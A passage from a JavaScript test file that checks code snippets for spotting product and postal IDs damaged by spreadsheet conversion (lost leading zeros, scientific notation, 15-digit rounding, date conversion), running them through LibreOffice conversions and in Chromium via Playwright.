  catch (e) { if (process.env.CI) throw e; console.log("SKIP di libreoffice (no soffice)"); return; }
  const dir = diFs.mkdtempSync(diPath.join(diOs.tmpdir(), "di-"));
  const ids = ["00123", "12345678901234567890", "123E5", "4901234567894"];
  diFs.writeFileSync(diPath.join(dir, "ids.csv"), ["Code", ...ids].join("\r\n") + "\r\n");
  for (const to of ["xlsx", "csv"]) {
    const out = diPath.join(dir, to);
    execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", "--infilter=CSV:44,34,76,1", "--convert-to", to, "--outdir", out, diPath.join(dir, "ids.csv")], { stdio: "pipe", timeout: 90000 });
    const cells = readIdColumn(diFs.readFileSync(diPath.join(out, "ids." + to)), "Code");
    if (process.env.DI_SHOW) console.log(to, JSON.stringify(cells));
    const found = findDamagedIds(cells, { knownIds: ids });
    if (process.env.DI_SHOW) console.log(JSON.stringify(found));
    assert.deepStrictEqual(found.find((f) => f.row === 2), { row: 2, text: "123", problem: "too short", candidates: ["00123"] });
    assert.strictEqual(found.find((f) => f.row === 5), undefined);
    // Calc rounds to 15 digits, so the stored ID is not among the candidates.
    if (to === "xlsx") assert.deepStrictEqual(found.find((f) => f.row === 3), { row: 3, text: "12345678901234600000", problem: "zeros after digit 15", candidates: [] });
    else assert.deepStrictEqual(found.find((f) => f.row === 4).candidates, ["123E5"]);
  }
});
ok("di: snippets have only ASCII characters", () => {
  for (const s of ["import * as XLSX from \"xlsx\";\n\nconst csv = \"Code\\n4.90123E+12\\n00123\\n\";\n\nconst converted = XLSX.read(csv, { type: \"string\" });\nXLSX.utils.sheet_to_json(converted.Sheets.Sheet1, { header: 1 });\n// [[\"Code\"], [4901230000000], [123]]\n\nconst asText = XLSX.read(csv, { type: \"string\", raw: true });\nXLSX.utils.sheet_to_json(asText.Sheets.Sheet1, { header: 1 });\n// [[\"Code\"], [\"4.90123E+12\"], [\"00123\"]]\n", "import * as XLSX from \"xlsx\";\n\n// The text to check for one cell.\nfunction idText(cell) {\n  // A date as displayed, such as \"2-Sep\". SheetJS gives no text for some formats.\n  if (cell.t === \"d\") return cell.w ?? \"(date)\";\n  if (cell.t === \"e\") return cell.w ?? \"#ERROR\"; // #N/A, whose stored value is 42\n  if (cell.t !== \"n\") return String(cell.v).trim();\n  // A format such as 00000 displays the number 123 as \"00123\". Keep those zeros.\n  if (/^0\\d+$/.test(cell.w) && Number(cell.w) === cell.v) return cell.w;\n  return String(cell.v); // the stored number, not the displayed 4.90123E+12\n}\n\n// data: an ArrayBuffer or Uint8Array with an .xlsx or .csv file.\n// Reads one column of the first sheet and skips its empty cells.\n// header: the exact column name. headerRow: the row number Excel shows.\nfunction readIdColumn(data, header, headerRow = 1) {\n  // raw: keep CSV cells as text. codepage 65001: read CSV as UTF-8.\n  // cellDates: mark date cells in .xlsx as \"d\".\n  const workbook = XLSX.read(data, { raw: true, codepage: 65001, cellDates: true });\n  const sheet = workbook.Sheets[workbook.SheetNames[0]];\n  if (!sheet[\"!ref\"]) throw new Error(\"The first sheet is empty\");\n  const { e: end } = XLSX.utils.decode_range(sheet[\"!ref\"]);\n  const cellAt = (r, c) => sheet[XLSX.utils.encode_cell({ r, c })];\n\n  let column = 0;\n  while (column <= end.c && String(cellAt(headerRow - 1, column)?.v).trim() !== header) column++;\n  if (column > end.c) throw new Error(\"No column named \" + header);\n\n  const cells = [];\n  // SheetJS counts rows from 0, so headerRow is the first row below the header.\n  for (let r = headerRow; r <= end.r; r++) {\n    const cell = cellAt(r, column);\n    const text = cell && cell.v !== undefined ? idText(cell) : \"\";\n    if (text) cells.push({ row: r + 1, text, isDate: cell.t === \"d\" });\n  }\n  return cells;\n}\n", "const SCIENTIFIC = /^\\d(?:[.,](\\d{1,20}))?E[+-]\\d{2,3}$/i; // 4.90123E+12 or 4,90123E+12\nconst SIX_THEN_ZEROS = /^[1-9]\\d{5}0{6,}$/; // 4901230000000: 4.90123E+12 saved again\nconst ENDS_IN_ZEROS = /^0*[1-9]\\d{14}0+$/; // 16 or more digits, zeros after the 15th\nconst MONTH = \"(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)\";\nconst DATE_TEXT = new RegExp(\n  `^(\\\\d{1,2}-${MONTH}(-\\\\d{2,4})?|${MONTH}-\\\\d{2}` +\n  \"|\\\\d{1,2}/\\\\d{1,2}/(\\\\d{2}|\\\\d{4})|\\\\d{1,2}\\\\.\\\\d{1,2}\\\\.\\\\d{4}|\\\\d{1,2}-\\\\d{1,2}-\\\\d{4}|\\\\d{4}[/-]\\\\d{1,2}[/-]\\\\d{1,2})$\", \"i\",\n); // 2-Sep, 2-Sep-26, Sep-26, 9/2/2026, 02.09.2026, 02-09-2026, 2026-09-02, 2026/9/2\n\n// The number Excel makes of an ID: no leading zeros, and zeros after the\n// 15th digit. Returns null for IDs that Excel does not read as a number.\nfunction asExcelNumber(id) {\n  if (/^\\d+$/.test(id)) {\n    const digits = id.replace(/^0+/, \"\");\n    return Number(digits.slice(0, 15).padEnd(digits.length, \"0\"));\n  }\n  const number = /^\\d+(\\.\\d+)?E[+-]?\\d+$/i.test(id) ? Number(id) : NaN; // 12E3\n  return Number.isFinite(number) ? number : null;\n}\n\n// The date Excel makes of SEPT2, MAR-1 or MARCH1: \"2-sep\", \"1-mar\". Otherwise null.\nconst MONTH_CODE = /^(Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|June?|July?|Aug(?:ust)?|Sept?(?:ember)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)-?(\\d{1,2})$/i;\nfunction asExcelDate(id) {\n  const [, month, day] = MONTH_CODE.exec(id) ?? [];\n  return day >= 1 && day <= 31 ? `${Number(day)}-${month.slice(0, 3).toLowerCase()}` : null;\n}\n\n// cells: [{ row, text, isDate }]. Pass at least one option if you can:\n//   length: the number of digits, if every ID has the same number of them.\n//   knownIds: the IDs you already store, as strings.\n// Returns the suspicious cells. candidates: the IDs each one may have been.\n// With knownIds, only stored IDs are suggested, even if you also pass length.\nfunction findDamagedIds(cells, { length = 0, knownIds = [] } = {}) {\n  const known = new Set(knownIds.map(String));\n  const idsByNumber = new Map();\n  const idsByDate = new Map();\n  for (const id of known) {\n    const date = asExcelDate(id);\n    if (date) idsByDate.set(date, [...(idsByDate.get(date) ?? []), id]);\n    const number = asExcelNumber(id);\n    if (number === null) continue;\n    if (!idsByNumber.has(number)) idsByNumber.set(number, []);\n    idsByNumber.get(number).push(id);\n  }\n\n  // Known IDs by how they look in scientific notation. Each number of decimals\n  // gets its own index, built the first time a cell needs it.\n  const indexes = new Map();\n  function idsShownAs(number, decimals) {\n    if (!indexes.has(decimals)) {\n      const index = new Map();\n      for (const [idNumber, ids] of idsByNumber) {\n        const shown = idNumber.toExponential(decimals);\n        if (!index.has(shown)) index.set(shown, []);\n        for (const id of ids) index.get(shown).push(id);\n      }\n      indexes.set(decimals, index);\n    }\n    return indexes.get(decimals).get(number.toExponential(decimals)) ?? [];\n  }\n\n  // 4.9E+12 may be 4.90000E+12 without its zeros, or any ID rounded to 4.9.\n  // List the first kind first.\n  function closestFirst(number, decimals) {\n    const all = idsShownAs(number, decimals);\n    return decimals < 5 ? [...new Set([...idsShownAs(number, 5), ...all])] : all;\n  }\n\n  // Known IDs that would look like this text after Excel converted them.\n  function matchesFor(text) {\n    const scientific = SCIENTIFIC.exec(text);\n    if (scientific) return closestFirst(Number(text.replace(\",\", \".\")), (scientific[1] ?? \"\").length);\n    if (SIX_THEN_ZEROS.test(text)) {\n      // 4901200000000 was 4.9012E+12: as many decimals as digits are left, minus one.\n      return closestFirst(Number(text), text.replace(/0+$/, \"\").length - 1);\n    }\n    return idsByNumber.get(asExcelNumber(text)) ?? [];\n  }\n\n  const matches = new Map(); // so that a repeated text is looked up once\n  const found = [];\n  for (const { row, text, isDate = false } of cells) {\n    const onlyDigits = /^\\d+$/.test(text);\n    // False for \"00123\" or 17 digits without zeros at the end: Excel would have changed them.\n    const mayBeConverted = onlyDigits && String(asExcelNumber(text)) === text;\n    let problem = null;\n    let candidates = [];\n    if (isDate || DATE_TEXT.test(text)) {\n      problem = \"date\";\n      candidates = [...(known.has(text) ? [text] : []), ...(idsByDate.get(text.toLowerCase()) ?? [])];\n    } else {\n      if (!matches.has(text)) matches.set(text, matchesFor(text));\n      candidates = matches.get(text);\n      if (SCIENTIFIC.test(text)) problem = \"scientific notation\";\n      else if (SIX_THEN_ZEROS.test(text)) problem = \"zeros after digit 6\";\n      else if (ENDS_IN_ZEROS.test(text)) problem = \"zeros after digit 15\";\n      else if (onlyDigits && text.length < length) problem = \"too short\";\n      else if (mayBeConverted && candidates.some((id) => /^0\\d/.test(id) && id.length > text.length)) problem = \"too short\";\n      else if (mayBeConverted && candidates.some((id) => id !== text)) problem = \"code read as a number\"; // 123E5\n    }\n    // Not damaged: the text is an ID you store and fits no other one.\n    if (known.has(text) && candidates.every((id) => id === text)) continue;\n    // Without stored IDs, a fixed length is enough to put the zeros back.\n    if (problem === \"too short\" && known.size === 0) candidates = [text.padStart(length, \"0\")];\n    if (problem) found.push({ row, text, problem, candidates });\n  }\n  return found;\n}\n", "const csv = [\n  \"Code\", \"4.90123E+12\", \"4512345678906\", \"123\", \"12345678901234500000\", \"2-Sep\", \"1.23E+07\",\n].join(\"\\n\");\nconst cells = readIdColumn(new TextEncoder().encode(csv), \"Code\");\n\nconst knownIds = [\n  \"4901234567894\", \"4901229999990\", \"4512345678906\", \"00123\", \"12345678901234567890\", \"SEPT2\", \"123E5\",\n];\nfindDamagedIds(cells, { knownIds });\n// [\n//   { row: 2, text: \"4.90123E+12\", problem: \"scientific notation\", candidates: [\"4901234567894\", \"4901229999990\"] },\n//   { row: 4, text: \"123\", problem: \"too short\", candidates: [\"00123\"] },\n//   { row: 5, text: \"12345678901234500000\", problem: \"zeros after digit 15\", candidates: [\"12345678901234567890\"] },\n//   { row: 6, text: \"2-Sep\", problem: \"date\", candidates: [\"SEPT2\"] },\n//   { row: 7, text: \"1.23E+07\", problem: \"scientific notation\", candidates: [\"123E5\"] }\n// ]\n", "const zipCells = [{ row: 2, text: \"501\" }, { row: 3, text: \"10001\" }];\nfindDamagedIds(zipCells, { length: 5 });\n// [{ row: 2, text: \"501\", problem: \"too short\", candidates: [\"00501\"] }]\n"]) assert(/^[\x0a\x20-\x7e]*$/.test(s));
});
ok("di: the functions work in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP di chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage();
    await page.addScriptTag({ path: diPath.join(diPath.dirname(require.resolve(process.env.XLSX_MODULE || "xlsx")), "dist", "xlsx.full.min.js") });
    const src = "const csv = [\n  \"Code\", \"4.90123E+12\", \"4512345678906\", \"123\", \"12345678901234500000\", \"2-Sep\", \"1.23E+07\",\n].join(\"\\n\");\nconst cells = readIdColumn(new TextEncoder().encode(csv), \"Code\");\n\nconst knownIds = [\n  \"4901234567894\", \"4901229999990\", \"4512345678906\", \"00123\", \"12345678901234567890\", \"SEPT2\", \"123E5\",\n];\nfindDamagedIds(cells, { knownIds });\n// [\n//   { row: 2, text: \"4.90123E+12\", problem: \"scientific notation\", candidates: [\"4901234567894\", \"4901229999990\"] },\n//   { row: 4, text: \"123\", problem: \"too short\", candidates: [\"00123\"] },\n//   { row: 5, text: \"12345678901234500000\", problem: \"zeros after digit 15\", candidates: [\"12345678901234567890\"] },\n//   { row: 6, text: \"2-Sep\", problem: \"date\", candidates: [\"SEPT2\"] },\n//   { row: 7, text: \"1.23E+07\", problem: \"scientific notation\", candidates: [\"123E5\"] }\n// ]\n";
    const got = await page.evaluate((code) => new Function(code)(), noImport("import * as XLSX from \"xlsx\";\n\n// The text to check for one cell.\nfunction idText(cell) {\n  // A date as displayed, such as \"2-Sep\". SheetJS gives no text for some formats.\n  if (cell.t === \"d\") return cell.w ?? \"(date)\";\n  if (cell.t === \"e\") return cell.w ?? \"#ERROR\"; // #N/A, whose stored value is 42\n  if (cell.t !== \"n\") return String(cell.v).trim();\n  // A format such as 00000 displays the number 123 as \"00123\". Keep those zeros.\n  if (/^0\\d+$/.test(cell.w) && Number(cell.w) === cell.v) return cell.w;\n  return String(cell.v); // the stored number, not the displayed 4.90123E+12\n}\n\n// data: an ArrayBuffer or Uint8Array with an .xlsx or .csv file.\n// Reads one column of the first sheet and skips its empty cells.\n// header: the exact column name. headerRow: the row number Excel shows.\nfunction readIdColumn(data, header, headerRow = 1) {\n  // raw: keep CSV cells as text. codepage 65001: read CSV as UTF-8.\n  // cellDates: mark date cells in .xlsx as \"d\".\n  const workbook = XLSX.read(data, { raw: true, codepage: 65001, cellDates: true });\n  const sheet = workbook.Sheets[workbook.SheetNames[0]];\n  if (!sheet[\"!ref\"]) throw new Error(\"The first sheet is empty\");\n  const { e: end } = XLSX.utils.decode_range(sheet[\"!ref\"]);\n  const cellAt = (r, c) => sheet[XLSX.utils.encode_cell({ r, c })];\n\n  let column = 0;\n  while (column <= end.c && String(cellAt(headerRow - 1, column)?.v).trim() !== header) column++;\n  if (column > end.c) throw new Error(\"No column named \" + header);\n\n  const cells = [];\n  // SheetJS counts rows from 0, so headerRow is the first row below the header.\n  for (let r = headerRow; r <= end.r; r++) {\n    const cell = cellAt(r, column);\n    const text = cell && cell.v !== undefined ? idText(cell) : \"\";\n    if (text) cells.push({ row: r + 1, text, isDate: cell.t === \"d\" });\n  }\n  return cells;\n}\n") + "const SCIENTIFIC = /^\\d(?:[.,](\\d{1,20}))?E[+-]\\d{2,3}$/i; // 4.90123E+12 or 4,90123E+12\nconst SIX_THEN_ZEROS = /^[1-9]\\d{5}0{6,}$/; // 4901230000000: 4.90123E+12 saved again\nconst ENDS_IN_ZEROS = /^0*[1-9]\\d{14}0+$/; // 16 or more digits, zeros after the 15th\nconst MONTH = \"(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)\";\nconst DATE_TEXT = new RegExp(\n  `^(\\\\d{1,2}-${MONTH}(-\\\\d{2,4})?|${MONTH}-\\\\d{2}` +\n  \"|\\\\d{1,2}/\\\\d{1,2}/(\\\\d{2}|\\\\d{4})|\\\\d{1,2}\\\\.\\\\d{1,2}\\\\.\\\\d{4}|\\\\d{1,2}-\\\\d{1,2}-\\\\d{4}|\\\\d{4}[/-]\\\\d{1,2}[/-]\\\\d{1,2})$\", \"i\",\n); // 2-Sep, 2-Sep-26, Sep-26, 9/2/2026, 02.09.2026, 02-09-2026, 2026-09-02, 2026/9/2\n\n// The number Excel makes of an ID: no leading zeros, and zeros after the\n// 15th digit. Returns null for IDs that Excel does not read as a number.\nfunction asExcelNumber(id) {\n  if (/^\\d+$/.test(id)) {\n    const digits = id.replace(/^0+/, \"\");\n    return Number(digits.slice(0, 15).padEnd(digits.length, \"0\"));\n  }\n  const number = /^\\d+(\\.\\d+)?E[+-]?\\d+$/i.test(id) ? Number(id) : NaN; // 12E3\n  return Number.isFinite(number) ? number : null;\n}\n\n// The date Excel makes of SEPT2, MAR-1 or MARCH1: \"2-sep\", \"1-mar\". Otherwise null.\nconst MONTH_CODE = /^(Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|June?|July?|Aug(?:ust)?|Sept?(?:ember)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)-?(\\d{1,2})$/i;\nfunction asExcelDate(id) {\n  const [, month, day] = MONTH_CODE.exec(id) ?? [];\n  return day >= 1 && day <= 31 ? `${Number(day)}-${month.slice(0, 3).toLowerCase()}` : null;\n}\n\n// cells: [{ row, text, isDate }]. Pass at least one option if you can:\n//   length: the number of digits, if every ID has the same number of them.\n//   knownIds: the IDs you already store, as strings.\n// Returns the suspicious cells. candidates: the IDs each one may have been.\n// With knownIds, only stored IDs are suggested, even if you also pass length.\nfunction findDamagedIds(cells, { length = 0, knownIds = [] } = {}) {\n  const known = new Set(knownIds.map(String));\n  const idsByNumber = new Map();\n  const idsByDate = new Map();\n  for (const id of known) {\n    const date = asExcelDate(id);\n    if (date) idsByDate.set(date, [...(idsByDate.get(date) ?? []), id]);\n    const number = asExcelNumber(id);\n    if (number === null) continue;\n    if (!idsByNumber.has(number)) idsByNumber.set(number, []);\n    idsByNumber.get(number).push(id);\n  }\n\n  // Known IDs by how they look in scientific notation. Each number of decimals\n  // gets its own index, built the first time a cell needs it.\n  const indexes = new Map();\n  function idsShownAs(number, decimals) {\n    if (!indexes.has(decimals)) {\n      const index = new Map();\n      for (const [idNumber, ids] of idsByNumber) {\n        const shown = idNumber.toExponential(decimals);\n        if (!index.has(shown)) index.set(shown, []);\n        for (const id of ids) index.get(shown).push(id);\n      }\n      indexes.set(decimals, index);\n    }\n    return indexes.get(decimals).get(number.toExponential(decimals)) ?? [];\n  }\n\n  // 4.9E+12 may be 4.90000E+12 without its zeros, or any ID rounded to 4.9.\n  // List the first kind first.\n  function closestFirst(number, decimals) {\n    const all = idsShownAs(number, decimals);\n    return decimals < 5 ? [...new Set([...idsShownAs(number, 5), ...all])] : all;\n  }\n\n  // Known IDs that would look like this text after Excel converted them.\n  function matchesFor(text) {\n    const scientific = SCIENTIFIC.exec(text);\n    if (scientific) return closestFirst(Number(text.replace(\",\", \".\")), (scientific[1] ?? \"\").length);\n    if (SIX_THEN_ZEROS.test(text)) {\n      // 4901200000000 was 4.9012E+12: as many decimals as digits are left, minus one.\n      return closestFirst(Number(text), text.replace(/0+$/, \"\").length - 1);\n    }\n    return idsByNumber.get(asExcelNumber(text)) ?? [];\n  }\n\n  const matches = new Map(); // so that a repeated text is looked up once\n  const found = [];\n  for (const { row, text, isDate = false } of cells) {\n    const onlyDigits = /^\\d+$/.test(text);\n    // False for \"00123\" or 17 digits without zeros at the end: Excel would have changed them.\n    const mayBeConverted = onlyDigits && String(asExcelNumber(text)) === text;\n    let problem = null;\n    let candidates = [];\n    if (isDate || DATE_TEXT.test(text)) {\n      problem = \"date\";\n      candidates = [...(known.has(text) ? [text] : []), ...(idsByDate.get(text.toLowerCase()) ?? [])];\n    } else {\n      if (!matches.has(text)) matches.set(text, matchesFor(text));\n      candidates = matches.get(text);\n      if (SCIENTIFIC.test(text)) problem = \"scientific notation\";\n      else if (SIX_THEN_ZEROS.test(text)) problem = \"zeros after digit 6\";\n      else if (ENDS_IN_ZEROS.test(text)) problem = \"zeros after digit 15\";\n      else if (onlyDigits && text.length < length) problem = \"too short\";\n      else if (mayBeConverted && candidates.some((id) => /^0\\d/.test(id) && id.length > text.length)) problem = \"too short\";\n      else if (mayBeConverted && candidates.some((id) => id !== text)) problem = \"code read as a number\"; // 123E5\n    }\n    // Not damaged: the text is an ID you store and fits no other one.\n    if (known.has(text) && candidates.every((id) => id === text)) continue;\n    // Without stored IDs, a fixed length is enough to put the zeros back.\n    if (problem === \"too short\" && known.size === 0) candidates = [text.padStart(length, \"0\")];\n    if (problem) found.push({ row, text, problem, candidates });\n  }\n  return found;\n}\n" + src.replace("\nfindDamagedIds(", "\nreturn findDamagedIds("));
    assert.deepStrictEqual(got, eval("(" + diComment(src) + ")"));
  } finally { await browser.close(); }
});
}
